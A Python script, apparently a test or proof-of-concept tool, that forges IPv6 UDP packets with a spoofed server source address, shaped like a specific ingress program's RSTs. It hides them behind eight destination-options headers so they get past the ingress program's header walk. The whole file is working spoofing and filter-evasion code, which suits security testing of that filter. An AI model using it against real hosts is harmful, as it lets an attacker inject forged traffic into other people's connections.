#!/usr/bin/env python3
# Sends real UDP over IPv6, shaped like the RSTs the ingress program hands a
# flow's UDP socket, from server:port to a host's UDP ports, behind more
# destination options headers than the ingress program walks:
#
#   inject_udp6.py <interface> <to mac> <to> <server> <port> <local port>... (root)
import socket
import struct
import sys

EXT_HEADERS = 8


def checksum(b):
    if len(b) % 2:
        b += b"\0"
    s = sum(struct.unpack("!%dH" % (len(b) // 2), b))
    while s >> 16:
        s = (s >> 16) + (s & 0xFFFF)
    return ~s & 0xFFFF


def main():
    ifname, mac, to, server, port = sys.argv[1], sys.argv[2], sys.argv[3], sys.argv[4], int(sys.argv[5])
    src, dst = socket.inet_pton(socket.AF_INET6, server), socket.inet_pton(socket.AF_INET6, to)
    sock = socket.socket(socket.AF_PACKET, socket.SOCK_RAW)
    sock.bind((ifname, 0))
    dst_mac = bytes.fromhex(mac.replace(":", ""))
    src_mac = open("/sys/class/net/%s/address" % ifname).read().strip()
    eth = dst_mac + bytes.fromhex(src_mac.replace(":", "")) + struct.pack("!H", 0x86DD)
    payload = struct.pack("!IBBHI", 0, 0x50, 0x14, 0xFFFF, 0)
    for local_port in map(int, sys.argv[6:]):
        length = 8 + len(payload)
        pseudo = src + dst + struct.pack("!IxxxB", length, 17)
        udp = struct.pack("!HHHH", port, local_port, length, 0) + payload
        udp = udp[:6] + struct.pack("!H", checksum(pseudo + udp) or 0xFFFF) + udp[8:]
        # Destination options, each a PadN of 6 bytes, the last pointing at UDP.
        ext = b""
        for i in range(EXT_HEADERS):
            nxt = 60 if i < EXT_HEADERS - 1 else 17
            ext += struct.pack("!BBBB", nxt, 0, 1, 4) + b"\0" * 4
        ip6 = struct.pack("!IHBB", 6 << 28, len(ext) + len(udp), 60, 64) + src + dst
        for _ in range(5):
            sock.send(eth + ip6 + ext + udp)
    print("sent forged UDP behind", EXT_HEADERS, "extension headers to ports", sys.argv[6:])


main()
